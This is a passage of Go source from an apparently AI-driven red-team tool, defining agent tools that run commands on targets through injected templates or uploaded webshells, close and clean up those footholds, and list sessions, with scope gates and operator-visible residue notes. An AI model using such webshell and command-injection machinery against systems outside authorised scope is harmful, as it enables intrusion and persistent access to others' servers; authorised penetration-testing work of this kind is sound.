				return getshellExecResult{}, errors.New("the session template is malformed; close the session and open a new one")
			}
			value = strings.Replace(sess.RenderTemplate, "{{CMD}}", command, 1)
		}
		req, err := traffic.WithProbeValue(seed, sess.Location, sess.Param, value)
		if err != nil {
			return getshellExecResult{}, fmt.Errorf("the command could not be placed in %q: %w", sess.Param, err)
		}
		return getshellExecResult{base: seed, request: req}, nil
	case db.RedteamKindWebshellHTTP:
		if strings.TrimSpace(sess.AuthExchangeID) == "" {
			return getshellExecResult{}, errors.New("the session has no authentication exchange; it cannot be used")
		}
		auth, err := reader.AccessExchange(ctx, trafficTask, sess.AuthExchangeID)
		if err != nil {
			return getshellExecResult{}, errors.New("the authentication exchange of this session cannot be read; it cannot be used")
		}
		req, err := traffic.WithProbeValue(auth, traffic.ProbeInQuery, sess.Param, command)
		if err != nil {
			return getshellExecResult{}, fmt.Errorf("the command could not be placed in %q: %w", sess.Param, err)
		}
		req.Body = nil
		req.Method = http.MethodGet
		req.Headers = redteamDropFraming(req.Headers)
		return getshellExecResult{base: auth, request: req}, nil
	}
	return getshellExecResult{}, fmt.Errorf("unsupported session kind %q", sess.Kind)
}

// --- getshell_close ---

type getshellCloseInput struct {
	SessionID int64 `json:"session_id"`
	Cleanup   *bool `json:"cleanup"`
}

type getshellCloseOutput struct {
	SessionID   int64    `json:"session_id"`
	State       string   `json:"state"`
	Cleaned     bool     `json:"cleaned"`
	Reason      string   `json:"reason,omitempty"`
	ExchangeIDs []string `json:"exchange_ids"`
	Note        string   `json:"note,omitempty"`
}

func (t *ToolSet) getshellCloseTool() actool.CoreTool {
	return actool.Build(actool.Spec{
		Name: toolGetShellClose,
		Description: "Close a GetShell session and clean up after it. A webshell session asks the uploaded file to delete itself and verifies the answer; " +
			"a cmd_http session has no artifact to remove. Success moves the session to closed, a failed teardown to cleanup_failed with an operator-visible note. " +
			"Always close a session you opened: an open foothold is state on the target.",
		Schema: obj(map[string]any{
			"session_id": map[string]any{"type": "integer"},
			"cleanup":    map[string]any{"type": "boolean", "description": "default true"},
		}, "session_id"),
		ReadOnly: func(json.RawMessage) bool { return false },
		Permissions: func(context.Context, json.RawMessage, permission.Context) permission.Decision {
			return permission.Allowed()
		},
		Run: func(ctx context.Context, input json.RawMessage, _ *actool.ToolContext) (actool.Result, error) {
			var in getshellCloseInput
			if err := json.Unmarshal(input, &in); err != nil {
				return actool.Errorf("invalid " + toolGetShellClose + " input: " + err.Error()), nil
			}
			out, err := runGetShellClose(ctx, t, in)
			if err != nil {
				return actool.Errorf(toolGetShellClose + ": " + err.Error()), nil
			}
			b, err := json.Marshal(out)
			if err != nil {
				return actool.Errorf(toolGetShellClose + ": the result could not be encoded"), nil
			}
			if out.State == db.RedteamStateCleanupFailed {
				return actool.Errorf(string(b)), nil
			}
			return actool.Text(string(b)), nil
		},
	})
}

func runGetShellClose(ctx context.Context, t *ToolSet, in getshellCloseInput) (*getshellCloseOutput, error) {
	rec, err := redteamGate(ctx, toolGetShellClose)
	if err != nil {
		return nil, err
	}
	ctx = WithWireRecorder(ctx, rec)
	reader, trafficTask, err := wafEvidenceReader(ctx, rec)
	if err != nil {
		return nil, err
	}
	sess, handle, err := redteamSessionFor(ctx, t, in.SessionID)
	if err != nil {
		return nil, err
	}
	doCleanup := in.Cleanup == nil || *in.Cleanup
	out := &getshellCloseOutput{SessionID: sess.ID, ExchangeIDs: []string{}}
	if sess.State == db.RedteamStateClosed {
		out.State, out.Cleaned = db.RedteamStateClosed, true
		out.Note = "the session was already closed"
		return out, nil
	}
	cleaned := true
	reason := ""
	if doCleanup && sess.Kind == db.RedteamKindWebshellHTTP {
		cleaned, reason, out.ExchangeIDs = getshellWebshellCleanup(ctx, reader, trafficTask, sess)
	}
	state := db.RedteamStateClosed
	if !cleaned {
		state = db.RedteamStateCleanupFailed
	}
	cleanupPayload, _ := json.Marshal(map[string]any{
		"kind": sess.Kind, "cleaned": cleaned, "reason": reason,
		"previous": json.RawMessage(defaultJSONObject(sess.Cleanup)),
	})
	if err := handle.SetRedteamSessionState(ctx, sess.ID, state, cleanupPayload); err != nil {
		return nil, fmt.Errorf("the session state could not be updated: %w", err)
	}
	out.State, out.Cleaned, out.Reason = state, cleaned, reason
	if state == db.RedteamStateCleanupFailed {
		out.Note = "the session could not be cleaned up: an artifact may remain on the target. The operator must be told"
	}
	getshellRecordClosed(ctx, t, sess, state, cleaned, out)
	return out, nil
}

// getshellWebshellCleanup asks the uploaded file to delete itself.
func getshellWebshellCleanup(ctx context.Context, reader accessExchangeReader, trafficTask int64, sess *db.RedteamSession) (bool, string, []string) {
	auth, err := reader.AccessExchange(ctx, trafficTask, sess.AuthExchangeID)
	if err != nil {
		return false, "the authentication exchange of this session cannot be read", nil
	}
	req, err := traffic.WithProbeValue(auth, traffic.ProbeInQuery, sess.Param, "__artex_cleanup__")
	if err != nil {
		return false, "the cleanup value could not be placed: " + err.Error(), nil
	}
	req.Body = nil
	req.Method = http.MethodGet
	req.Headers = redteamDropFraming(req.Headers)
	sender := newRedteamSender(ctx, toolGetShellClose, auth)
	wireReq, err := sender.request(req)
	if err != nil {
		return false, err.Error(), nil
	}
	answer, shown, derr := sender.deliver(wireReq, true)
	ids := []string{}
	if shown.ExchangeID != "" {
		ids = append(ids, shown.ExchangeID)
	}
	if derr != nil {
		return false, "the cleanup request was not completed: " + derr.Error(), ids
	}
	if strings.Contains(string(answer.Body), "ARTEX-REMOVED") {
		return true, "", ids
	}
	if answer.Status == 404 {
		return true, "the shell already returns 404, so it is gone", ids
	}
	return false, fmt.Sprintf("the cleanup request answered status %d", answer.Status), ids
}

// getshellRecordClosed appends the closing foothold and capability facts.
func getshellRecordClosed(ctx context.Context, t *ToolSet, sess *db.RedteamSession, state string, cleaned bool, out *getshellCloseOutput) {
	payload := map[string]any{
		"subtype": db.FactSubtypeFoothold, "session_id": sess.ID, "kind": sess.Kind, "state": state,
		"host": sess.Host, "url": sess.URL, "verified": sess.VerifiedAt != nil,
		"marker_hash": sess.MarkerHash, "evidence_ids": append(append([]string{}, sess.EvidenceIDs...), out.ExchangeIDs...),
		"cleanup_status": map[string]any{"cleaned": cleaned, "reason": out.Reason},
	}
	if sess.VerifiedAt != nil {
		payload["verified_at"] = redteamNowRFC3339(*sess.VerifiedAt)
	}
	payload["expires_at"] = redteamNowRFC3339(sess.ExpiresAt)
	if id, err := t.ts.AddNode(db.KindFact, payload, 0, "confirmed", t.worker, nil); err == nil {
		if redteamIntent(ctx) > 0 {
			_ = t.ts.Link(redteamIntent(ctx), db.RelYields, id)
		}
	}
	capPayload := map[string]any{
		"subtype": db.FactSubtypeCapability, "status": "closed",
		"holder": fmt.Sprintf("foothold:%d", sess.ID), "verb": "execute_command",
		"object": sess.Host, "confidence": "observed", "verified": false,
		"evidence": fmt.Sprintf("session %d is %s", sess.ID, state),
	}
	if sess.CapabilityNodeID > 0 {
		capPayload["replaces"] = sess.CapabilityNodeID
	}
	if _, err := t.ts.AddNode(db.KindFact, capPayload, 0, "confirmed", t.worker, nil); err != nil {
		out.Note = strings.TrimSpace(out.Note + " the capability could not be marked closed")
	}
}

func defaultJSONObject(raw json.RawMessage) []byte {
	if len(raw) == 0 || !json.Valid(raw) {
		return []byte(`{}`)
	}
	return raw
}

// --- getshell_list ---

type getshellListInput struct {
	States []string `json:"states"`
}

type getshellListOutput struct {
	Sessions []map[string]any `json:"sessions"`
	Note     string           `json:"note,omitempty"`
}

func (t *ToolSet) getshellListTool() actool.CoreTool {
	return actool.Build(actool.Spec{
		Name: toolGetShellList,
		Description: "List this task's GetShell sessions: id, kind, host, state, verified_at, expires_at and last_used_at. " +
			"Read-only: it sends no request and returns no token, command text or response body.",
		Schema: obj(map[string]any{
			"states": map[string]any{"type": "array", "items": map[string]any{"type": "string",
				"enum": []any{db.RedteamStateActive, db.RedteamStateStale, db.RedteamStateClosed, db.RedteamStateCleanupFailed}}},
		}),
		ReadOnly: func(json.RawMessage) bool { return true },
		Permissions: func(context.Context, json.RawMessage, permission.Context) permission.Decision {
			return permission.Allowed()
		},
		Run: func(ctx context.Context, input json.RawMessage, _ *actool.ToolContext) (actool.Result, error) {
			if !RedteamEnabledFrom(ctx) {
				return actool.Errorf(toolGetShellList + " refused: the red-team exploitation switch is off"), nil
			}
			var in getshellListInput
			if err := json.Unmarshal(input, &in); err != nil {
				return actool.Errorf("invalid " + toolGetShellList + " input"), nil
			}
			if t == nil || t.ts == nil {
				return actool.Errorf(toolGetShellList + ": this run has no exploration graph"), nil
			}
			sessions, err := t.ts.RedteamSessions(ctx, in.States, 50)
			if err != nil {
				return actool.Errorf(toolGetShellList + ": " + err.Error()), nil
			}
			out := &getshellListOutput{Sessions: []map[string]any{}}
			for _, sess := range sessions {
				out.Sessions = append(out.Sessions, getshellSessionSummary(sess))
			}
			if len(out.Sessions) == 0 {
				out.Note = "no GetShell session of this task matches"
			}
			b, _ := json.Marshal(out)
			return actool.Text(string(b)), nil
		},
	})
}

func getshellSessionSummary(sess *db.RedteamSession) map[string]any {
	entry := map[string]any{
		"id": sess.ID, "kind": sess.Kind, "state": sess.State, "host": sess.Host,
		"expires_at": redteamNowRFC3339(sess.ExpiresAt),
	}
	if sess.VerifiedAt != nil {
		entry["verified_at"] = redteamNowRFC3339(*sess.VerifiedAt)
	}
	if sess.LastUsedAt != nil {
		entry["last_used_at"] = redteamNowRFC3339(*sess.LastUsedAt)
	}
	if sess.IntentID > 0 {
		entry["intent_id"] = sess.IntentID
	}
	return entry
}

// --- shared: session expiry janitor and task cleanup ---

// RedteamExpireStaleSessions marks every session past its expiry as stale. Called
// once at startup so a restart never resumes a foothold.
func RedteamExpireStaleSessions(ctx context.Context, handle *db.DB) (int64, error) {
	if handle == nil {
		return 0, errors.New("database unavailable")
	}
	return handle.ExpireRedteamSessions(ctx, []string{db.RedteamStateActive})
}

// redteamSessionsForTask lists a task's sessions; used by the task lifecycle
// hooks in the server package.
func RedteamSessionsForTask(ctx context.Context, handle *db.DB, taskID string, states []string) ([]*db.RedteamSession, error) {
	if handle == nil {
		return nil, errors.New("database unavailable")
	}
	return handle.RedteamSessionsByTask(ctx, taskID, states, 200)
}

// RedteamTaskCleanup handles the sessions of a task that is being paused,
// stopped or deleted.
//
// A teardown request needs a verified task scope and a live evidence recorder,
// which a control operation no longer has once the task is stopping. So this
// function does exactly what it can prove: a cmd_http session has no artifact on
// the target and is closed, a webshell_http session is recorded as
// cleanup_failed with a residue note the operator can see. It never claims a
// cleanup it did not perform and never blocks the control operation for longer
// than timeout.
func RedteamTaskCleanup(ctx context.Context, handle *db.DB, taskID string, timeout time.Duration) (closed, failed int, note string) {
	if handle == nil {
		return 0, 0, ""
	}
	ctx, cancel := context.WithTimeout(context.WithoutCancel(ctx), timeout)
	defer cancel()
	sessions, err := RedteamSessionsForTask(ctx, handle, taskID, []string{db.RedteamStateActive})
	if err != nil {
		return 0, 0, "the task's GetShell sessions could not be read: " + err.Error()
	}
	var residue []string
	for _, sess := range sessions {
		if ctx.Err() != nil {
			failed++
			residue = append(residue, fmt.Sprintf("session %d (%s on %s) was not settled: cleanup ran out of time", sess.ID, sess.Kind, sess.Host))
			break
		}
		if sess.Kind == db.RedteamKindCmdHTTP {
			if err := handle.SetRedteamSessionState(ctx, sess.ID, db.RedteamStateClosed, []byte(`{"cleaned":true,"reason":"cmd_http has no artifact on the target"}`)); err != nil {
				failed++
				residue = append(residue, fmt.Sprintf("session %d (%s on %s) could not be closed: %v", sess.ID, sess.Kind, sess.Host, err))
				continue
			}
			closed++
			continue
		}
		payload, _ := json.Marshal(map[string]any{
			"cleaned": false,
			"reason":  "the task stopped before getshell_close ran; the uploaded file may remain on the target",
		})
		if err := handle.SetRedteamSessionState(ctx, sess.ID, db.RedteamStateCleanupFailed, payload); err != nil {
			failed++
			residue = append(residue, fmt.Sprintf("session %d (%s on %s) could not be marked: %v", sess.ID, sess.Kind, sess.Host, err))
			continue
		}
		failed++
		residue = append(residue, fmt.Sprintf("session %d (%s on %s): the uploaded webshell needs manual removal", sess.ID, sess.Kind, sess.Host))
	}
	if len(residue) > 0 {
		note = "getshell residue: " + strings.Join(residue, "; ")
	}
	return closed, failed, note
}

// redteamSessionRefusalForScope reports whether a session's URL is outside the
// current task scope. It is used by the goal gate, which must not credit a
// foothold on a host the task no longer covers.
func redteamSessionInScope(ctx context.Context, rawURL string) bool {
	if strings.TrimSpace(rawURL) == "" {
		return false
	}
	return intercept.GateRenderedURL(ctx, "prove_goal", rawURL).Code == ""
}
